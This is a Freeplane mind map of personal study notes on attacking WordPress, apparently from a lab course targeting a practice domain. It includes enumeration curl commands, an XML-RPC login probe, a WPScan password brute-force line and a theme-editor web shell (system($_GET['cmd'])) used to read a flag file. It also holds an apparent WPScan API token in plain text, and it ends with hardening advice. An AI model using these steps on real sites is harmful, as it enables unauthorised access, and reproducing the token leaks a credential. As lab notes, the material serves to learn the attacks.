<map version="freeplane 1.12.15">
<!--To view this file, download free mind mapping software Freeplane from https://www.freeplane.org -->
<bookmarks/>
<node TEXT="Hacking WordPress" FOLDED="false" ID="ID_696401721" CREATED="1610381621824" MODIFIED="1794809382317" STYLE="oval">
<font SIZE="18"/>
<hook NAME="MapStyle" zoom="0.6830134">
    <properties edgeColorConfiguration="#808080ff,#ff0000ff,#0000ffff,#00ff00ff,#ff00ffff,#00ffffff,#7c0000ff,#00007cff,#007c00ff,#7c007cff,#007c7cff,#7c7c00ff" show_icon_for_attributes="true" auto_compact_layout="true" show_tags="UNDER_NODES" associatedTemplateLocation="template:/standard-1.6.mm" show_note_icons="true" fit_to_viewport="false" show_icons="BESIDE_NODES" showTagCategories="false"/>
    <tags category_separator="::"/>

<map_styles>
<stylenode LOCALIZED_TEXT="styles.root_node" STYLE="oval" UNIFORM_SHAPE="true" VGAP_QUANTITY="24 pt">
<font SIZE="24"/>
<stylenode LOCALIZED_TEXT="styles.predefined" POSITION="bottom_or_right" STYLE="bubble">
<stylenode LOCALIZED_TEXT="default" ID="ID_271890427" ICON_SIZE="12 pt" COLOR="#000000" STYLE="fork">
<arrowlink SHAPE="CUBIC_CURVE" COLOR="#000000" WIDTH="2" TRANSPARENCY="200" DASH="" FONT_SIZE="9" FONT_FAMILY="SansSerif" DESTINATION="ID_271890427" STARTARROW="NONE" ENDARROW="DEFAULT"/>
<font NAME="SansSerif" SIZE="10" BOLD="false" ITALIC="false"/>
<richcontent TYPE="DETAILS" CONTENT-TYPE="plain/auto"/>
<richcontent TYPE="NOTE" CONTENT-TYPE="plain/auto"/>
</stylenode>
<stylenode LOCALIZED_TEXT="defaultstyle.details"/>
<stylenode LOCALIZED_TEXT="defaultstyle.tags">
<font SIZE="10"/>
</stylenode>
<stylenode LOCALIZED_TEXT="defaultstyle.attributes">
<font SIZE="9"/>
</stylenode>
<stylenode LOCALIZED_TEXT="defaultstyle.note" COLOR="#000000" BACKGROUND_COLOR="#ffffff" TEXT_ALIGN="LEFT"/>
<stylenode LOCALIZED_TEXT="defaultstyle.floating">
<edge STYLE="hide_edge"/>
<cloud COLOR="#f0f0f0" SHAPE="ROUND_RECT"/>
</stylenode>
<stylenode LOCALIZED_TEXT="defaultstyle.selection" BACKGROUND_COLOR="#afd3f7" BORDER_COLOR_LIKE_EDGE="false" BORDER_COLOR="#afd3f7"/>
</stylenode>
<stylenode LOCALIZED_TEXT="styles.user-defined" POSITION="bottom_or_right" STYLE="bubble">
<stylenode LOCALIZED_TEXT="styles.topic" COLOR="#18898b" STYLE="fork">
<font NAME="Liberation Sans" SIZE="10" BOLD="true"/>
</stylenode>
<stylenode LOCALIZED_TEXT="styles.subtopic" COLOR="#cc3300" STYLE="fork">
<font NAME="Liberation Sans" SIZE="10" BOLD="true"/>
</stylenode>
<stylenode LOCALIZED_TEXT="styles.subsubtopic" COLOR="#669900">
<font NAME="Liberation Sans" SIZE="10" BOLD="true"/>
</stylenode>
<stylenode LOCALIZED_TEXT="styles.important" ID="ID_67550811">
<icon BUILTIN="yes"/>
<arrowlink COLOR="#003399" TRANSPARENCY="255" DESTINATION="ID_67550811"/>
</stylenode>
<stylenode LOCALIZED_TEXT="styles.flower" COLOR="#ffffff" BACKGROUND_COLOR="#255aba" STYLE="oval" TEXT_ALIGN="CENTER" BORDER_WIDTH_LIKE_EDGE="false" BORDER_WIDTH="22 pt" BORDER_COLOR_LIKE_EDGE="false" BORDER_COLOR="#f9d71c" BORDER_DASH_LIKE_EDGE="false" BORDER_DASH="CLOSE_DOTS" MAX_WIDTH="6 cm" MIN_WIDTH="3 cm"/>
</stylenode>
<stylenode LOCALIZED_TEXT="styles.AutomaticLayout" POSITION="bottom_or_right" STYLE="bubble">
<stylenode LOCALIZED_TEXT="AutomaticLayout.level.root" COLOR="#000000" STYLE="oval" SHAPE_HORIZONTAL_MARGIN="10 pt" SHAPE_VERTICAL_MARGIN="10 pt">
<font SIZE="18"/>
</stylenode>
<stylenode LOCALIZED_TEXT="AutomaticLayout.level,1" COLOR="#0033ff">
<font SIZE="16"/>
</stylenode>
<stylenode LOCALIZED_TEXT="AutomaticLayout.level,2" COLOR="#00b439">
<font SIZE="14"/>
</stylenode>
<stylenode LOCALIZED_TEXT="AutomaticLayout.level,3" COLOR="#990000">
<font SIZE="12"/>
</stylenode>
<stylenode LOCALIZED_TEXT="AutomaticLayout.level,4" COLOR="#111111">
<font SIZE="10"/>
</stylenode>
<stylenode LOCALIZED_TEXT="AutomaticLayout.level,5"/>
<stylenode LOCALIZED_TEXT="AutomaticLayout.level,6"/>
<stylenode LOCALIZED_TEXT="AutomaticLayout.level,7"/>
<stylenode LOCALIZED_TEXT="AutomaticLayout.level,8"/>
<stylenode LOCALIZED_TEXT="AutomaticLayout.level,9"/>
<stylenode LOCALIZED_TEXT="AutomaticLayout.level,10"/>
<stylenode LOCALIZED_TEXT="AutomaticLayout.level,11"/>
</stylenode>
</stylenode>
</map_styles>
</hook>
<hook NAME="AutomaticEdgeColor" COUNTER="10" RULE="ON_BRANCH_CREATION"/>
<node TEXT="WordPress Structure" POSITION="bottom_or_right" ID="ID_1498791243" CREATED="1794809796972" MODIFIED="1794809798492">
<edge COLOR="#ff0000"/>
<node TEXT="Key WordPress Files" ID="ID_1734833296" CREATED="1794809822327" MODIFIED="1794809823532">
<node TEXT="index.php" ID="ID_128033960" CREATED="1795077421608" MODIFIED="1795077424876">
<node TEXT="the homepage" ID="ID_1904566743" CREATED="1795077437159" MODIFIED="1795077438661"/>
</node>
<node TEXT="license.txt" ID="ID_1015718311" CREATED="1795077446247" MODIFIED="1795077448059">
<node TEXT="contains useful information such as the WordPress version installed" ID="ID_1661155253" CREATED="1795077465291" MODIFIED="1795077485126"/>
</node>
<node TEXT="wp-activate.php" ID="ID_751366317" CREATED="1795077496078" MODIFIED="1795077497376">
<node TEXT="used for the email activation process when setting up a new WordPress site" ID="ID_1050457548" CREATED="1795077508627" MODIFIED="1795077510179"/>
</node>
<node TEXT="wp-admin" ID="ID_1011997461" CREATED="1795078087620" MODIFIED="1795078088662">
<node TEXT="folder contains the login page for administrator access and the backend dashboard" ID="ID_1873626493" CREATED="1795078325047" MODIFIED="1795078326901">
<node TEXT="/wp-admin/login.php" ID="ID_1557436121" CREATED="1795078344478" MODIFIED="1795078345918"/>
<node TEXT="/wp-admin/wp-login.php" ID="ID_1906274021" CREATED="1795078353547" MODIFIED="1795078354537"/>
<node TEXT="/login.php" ID="ID_668398046" CREATED="1795078360419" MODIFIED="1795078360966"/>
<node TEXT="/wp-login.php" ID="ID_1131702568" CREATED="1795078366105" MODIFIED="1795078366681"/>
</node>
</node>
<node TEXT="xmlrpc.php" ID="ID_1070803908" CREATED="1795078514450" MODIFIED="1795078516011"/>
</node>
<node TEXT="WordPress Configuration File" ID="ID_88614037" CREATED="1795078566889" MODIFIED="1795078567922">
<node TEXT="wp-config.php" ID="ID_1141319512" CREATED="1795078578595" MODIFIED="1795078580014">
<node TEXT=" contains information required by WordPress to connect to the database,..." ID="ID_742677266" CREATED="1795078602726" MODIFIED="1795078632242"/>
</node>
</node>
<node TEXT="Key WordPress Directories" ID="ID_1949296610" CREATED="1795079189980" MODIFIED="1795079192933">
<node TEXT="wp-content" ID="ID_1710491874" CREATED="1795079284593" MODIFIED="1795079286108">
<node TEXT="main directory where plugins and themes are stored" ID="ID_1749297242" CREATED="1795079390428" MODIFIED="1795079400537"/>
</node>
<node TEXT="uploads/ is usually where any files uploaded to the platform are stored." ID="ID_1095145083" CREATED="1795079381478" MODIFIED="1795079382477"/>
<node TEXT="wp-includes" ID="ID_1598490356" CREATED="1795079439582" MODIFIED="1795079440906">
<node TEXT="contains everything except for the administrative components and the themes that belong to the website" ID="ID_1576050295" CREATED="1795079454923" MODIFIED="1795079473493"/>
</node>
</node>
<node TEXT="WordPress User Roles" ID="ID_1701224567" CREATED="1795079511471" MODIFIED="1795079513216">
<node TEXT="Administrator" ID="ID_596768488" CREATED="1795079561051" MODIFIED="1795079562259"/>
<node TEXT="Editor" ID="ID_1452432158" CREATED="1795079568926" MODIFIED="1795079571080">
<node TEXT="can publish and manage posts, including the posts of other users." ID="ID_1261611909" CREATED="1795079571473" MODIFIED="1795079614517"/>
</node>
<node TEXT="Author" ID="ID_1879328309" CREATED="1795079607447" MODIFIED="1795079616790"/>
<node TEXT="Contributor" ID="ID_1545202125" CREATED="1795079625070" MODIFIED="1795079625885">
<node TEXT="can write and manage their own posts but cannot publish" ID="ID_282370585" CREATED="1795079703057" MODIFIED="1795079704816"/>
</node>
<node TEXT="Subscriber" ID="ID_1940275522" CREATED="1795079711838" MODIFIED="1795079713879"/>
</node>
</node>
<node TEXT="WordPress Core Version Enumeration" POSITION="bottom_or_right" ID="ID_1339290892" CREATED="1795080467622" MODIFIED="1795080468714">
<edge COLOR="#0000ff"/>
<node TEXT="look for: &lt;meta name=&quot;generator&quot;" ID="ID_567499552" CREATED="1795080695354" MODIFIED="1795080701972">
<node TEXT=" curl -s -X GET http://blog.inlanefreight.com | grep &apos;&lt;meta name=&quot;generator&quot;&apos;" ID="ID_1763478182" CREATED="1795080715317" MODIFIED="1795080716886"/>
</node>
<node TEXT="Links to CSS (style sheets) and JS (JavaScript) can also provide hints about the version number." ID="ID_1237602647" CREATED="1795080795465" MODIFIED="1795080796219"/>
</node>
<node TEXT="Plugins and Themes Enumeration" POSITION="bottom_or_right" ID="ID_171289393" CREATED="1795080829641" MODIFIED="1795080832421">
<edge COLOR="#00ff00"/>
<node TEXT="Plugins" ID="ID_870471401" CREATED="1795574970596" MODIFIED="1795574972614">
<node TEXT="curl -s -X GET http://blog.inlanefreight.com | sed &apos;s/href=/\n/g&apos; | sed &apos;s/src=/\n/g&apos; | grep &apos;wp-content/plugins/*&apos; | cut -d&quot;&apos;&quot; -f2" ID="ID_1026667466" CREATED="1795574981671" MODIFIED="1795574983275"/>
</node>
<node TEXT="Themes" ID="ID_1487750495" CREATED="1795575005581" MODIFIED="1795575007458">
<node TEXT="curl -s -X GET http://blog.inlanefreight.com | sed &apos;s/href=/\n/g&apos; | sed &apos;s/src=/\n/g&apos; | grep &apos;themes&apos; | cut -d&quot;&apos;&quot; -f2" ID="ID_762217021" CREATED="1795575020199" MODIFIED="1795575021643"/>
</node>
<node TEXT="Plugins Active Enumeration" ID="ID_1256720344" CREATED="1795575383020" MODIFIED="1795575384263">
<node TEXT="curl -I -X GET http://blog.inlanefreight.com/wp-content/plugins/mail-masta" ID="ID_1335784755" CREATED="1795575418647" MODIFIED="1795575420166"/>
</node>
<node TEXT="Tools" ID="ID_280976273" CREATED="1795575442123" MODIFIED="1795575444396">
<node TEXT="wfuzz or WPScan" ID="ID_1089069611" CREATED="1795575445202" MODIFIED="1795575446480"/>
</node>
</node>
<node TEXT="Directory Indexing" POSITION="bottom_or_right" ID="ID_853620851" CREATED="1795575668533" MODIFIED="1795575670225">
<edge COLOR="#ff00ff"/>
<node TEXT="curl -s -X GET http://blog.inlanefreight.com/wp-content/plugins/mail-masta/ | html2text" ID="ID_1764715435" CREATED="1795578068991" MODIFIED="1795578070217"/>
</node>
<node TEXT="User Enumeration" POSITION="bottom_or_right" ID="ID_242489477" CREATED="1795580822646" MODIFIED="1795580823570">
<edge COLOR="#00ffff"/>
<node TEXT="First Method" ID="ID_1755527785" CREATED="1795581117007" MODIFIED="1795581119489">
<node TEXT="uncover the ID assigned to the user and their corresponding username" ID="ID_1442565262" CREATED="1795581206413" MODIFIED="1795581207955">
<node TEXT="404 Not Found error if the user does not exist" ID="ID_695160181" CREATED="1795581525288" MODIFIED="1795581534830"/>
</node>
</node>
<node TEXT="Second Method" ID="ID_1407251702" CREATED="1795581557678" MODIFIED="1795581558527">
<node TEXT="work before version 4.7.1, later versions only show whether a user is configured or not" ID="ID_1570483405" CREATED="1795582408454" MODIFIED="1795582421146">
<node TEXT="curl http://blog.inlanefreight.com/wp-json/wp/v2/users | jq" ID="ID_1699241498" CREATED="1795582440125" MODIFIED="1795582442880"/>
</node>
</node>
</node>
<node TEXT="Login" POSITION="bottom_or_right" ID="ID_1941643151" CREATED="1795582543400" MODIFIED="1795582545132">
<edge COLOR="#7c0000"/>
<node TEXT="via the login page or the xmlrpc.php page" ID="ID_1648440425" CREATED="1795582712350" MODIFIED="1795582714296">
<node TEXT="curl -X POST -d &quot;&lt;methodCall&gt;&lt;methodName&gt;wp.getUsersBlogs&lt;/methodName&gt;&lt;params&gt;&lt;param&gt;&lt;value&gt;admin&lt;/value&gt;&lt;/param&gt;&lt;param&gt;&lt;value&gt;asdasd&lt;/value&gt;&lt;/param&gt;&lt;/params&gt;&lt;/methodCall&gt;&quot; http://blog.inlanefreight.com/xmlrpc.php" ID="ID_1799742864" CREATED="1795582737083" MODIFIED="1795582738769"/>
<node TEXT="&lt;methodCall&gt;&#xa;&lt;methodName&gt;system.listMethods&lt;/methodName&gt;&#xa;&lt;params&gt;&lt;/params&gt;&#xa;&lt;/methodCall&gt;" ID="ID_674205380" CREATED="1795583244003" MODIFIED="1795583245697">
<node TEXT="url -X POST -d &quot;&lt;methodCall&gt;&lt;methodName&gt;system.listMethods&lt;/methodName&gt;&lt;params&gt;&lt;/params&gt;&lt;/methodCall&gt;&quot; http://154.57.164.77:33449/xmlrpc.php | html2text" ID="ID_1759871913" CREATED="1795583473530" MODIFIED="1795583485772">
<node TEXT="đếm: echo &quot;sth&quot; | wc -w" ID="ID_1795470495" CREATED="1795583569637" MODIFIED="1795583596063"/>
</node>
</node>
</node>
</node>
<node TEXT="WPScan" POSITION="bottom_or_right" ID="ID_978115288" CREATED="1795583638715" MODIFIED="1795583640483">
<edge COLOR="#00007c"/>
<node TEXT="gem install wpscan" ID="ID_576688571" CREATED="1795583669433" MODIFIED="1795583671240"/>
<node TEXT="wpscan --hh" ID="ID_838249408" CREATED="1795583678585" MODIFIED="1795583679772"/>
<node TEXT="can use the WPVulnDB database" ID="ID_912196132" CREATED="1795584730246" MODIFIED="1795584744036"/>
<node TEXT="Enumeration" ID="ID_436817807" CREATED="1795584780385" MODIFIED="1795584781668">
<node TEXT="wpscan --url http://blog.inlanefreight.com --enumerate --api-token Kffr4fdJzy9qVcTk&lt;SNIP&gt;" ID="ID_650751324" CREATED="1795584789617" MODIFIED="1795584791127">
<node TEXT="lt4NL8W6nT758d3wfOuhqgFtem5wkXlkfpDyeBcGLnE (API token)" ID="ID_1627283399" CREATED="1795594902544" MODIFIED="1795594929709"/>
</node>
</node>
</node>
<node TEXT="Exploiting a Vulnerable Plugin" POSITION="bottom_or_right" ID="ID_1921115141" CREATED="1795585979360" MODIFIED="1795585980875">
<edge COLOR="#007c00"/>
<node TEXT="WordPress User Bruteforce" ID="ID_1796777525" CREATED="1795589161359" MODIFIED="1795589163251">
<node TEXT="the tool uses two kinds of login brute force attacks" ID="ID_72978018" CREATED="1795589521609" MODIFIED="1795589536787">
<node TEXT="xmlrpc" ID="ID_1894756511" CREATED="1795589559079" MODIFIED="1795589560500">
<node TEXT="wpscan --password-attack xmlrpc -t 20 -U admin, david -P passwords.txt --url http://blog.inlanefreight.com" ID="ID_1544120103" CREATED="1795589608920" MODIFIED="1795589610243"/>
</node>
<node TEXT="wp-login" ID="ID_1408751612" CREATED="1795589561344" MODIFIED="1795589569945"/>
</node>
</node>
<node TEXT="Remote Code Execution (RCE) via the Theme Editor" ID="ID_723256727" CREATED="1795589958418" MODIFIED="1795589959883">
<node TEXT="Click on Appearance on the side panel and select Theme Editor" ID="ID_715300400" CREATED="1795591754952" MODIFIED="1795591757361">
<node TEXT="sửa code theme, thêm system($_GET[&apos;cmd&apos;]); vào" ID="ID_1177736616" CREATED="1795591758973" MODIFIED="1795591821030"/>
</node>
<node TEXT="curl -X GET &quot;http://154.57.164.80:32756/wp-content/themes/twentyseventeen/404.php?cmd=cat%20/home/wp-user/flag.txt&quot;" ID="ID_997034162" CREATED="1795591825054" MODIFIED="1795591851300"/>
</node>
<node TEXT="Automating WordPress Exploitation" ID="ID_348120100" CREATED="1795591900199" MODIFIED="1795591901954">
<node TEXT="msfconsole" ID="ID_670926629" CREATED="1795591933410" MODIFIED="1795591964838">
<node TEXT="search wp_admin" ID="ID_343007771" CREATED="1795591965445" MODIFIED="1795591966750"/>
</node>
</node>
</node>
<node TEXT="WordPress Hardening" POSITION="bottom_or_right" ID="ID_1311865056" CREATED="1795592861268" MODIFIED="1795592863254">
<edge COLOR="#007c7c"/>
<node TEXT="modify the wp-config.php file to enable automatic updates by inserting the following lines" ID="ID_1841529050" CREATED="1795592937185" MODIFIED="1795592938685">
<node TEXT="define( &apos;WP_AUTO_UPDATE_CORE&apos;, true );" ID="ID_1250306118" CREATED="1795592944422" MODIFIED="1795592945825"/>
<node TEXT="add_filter( &apos;auto_update_plugin&apos;, &apos;__return_true&apos; );" ID="ID_1586430479" CREATED="1795592951382" MODIFIED="1795592952656"/>
<node TEXT="add_filter( &apos;auto_update_theme&apos;, &apos;__return_true&apos; );" ID="ID_1790303113" CREATED="1795592958082" MODIFIED="1795592959507"/>
</node>
<node TEXT="WordPress security plugins" ID="ID_1046070469" CREATED="1795593197980" MODIFIED="1795593198976">
<node TEXT="Sucuri Security" ID="ID_689213607" CREATED="1795593218377" MODIFIED="1795593219624"/>
<node TEXT="iThemes Security" ID="ID_1133428480" CREATED="1795593227656" MODIFIED="1795593228721"/>
<node TEXT="Wordfence Security" ID="ID_101922852" CREATED="1795593233748" MODIFIED="1795593235458"/>
</node>
</node>
</node>
</map>
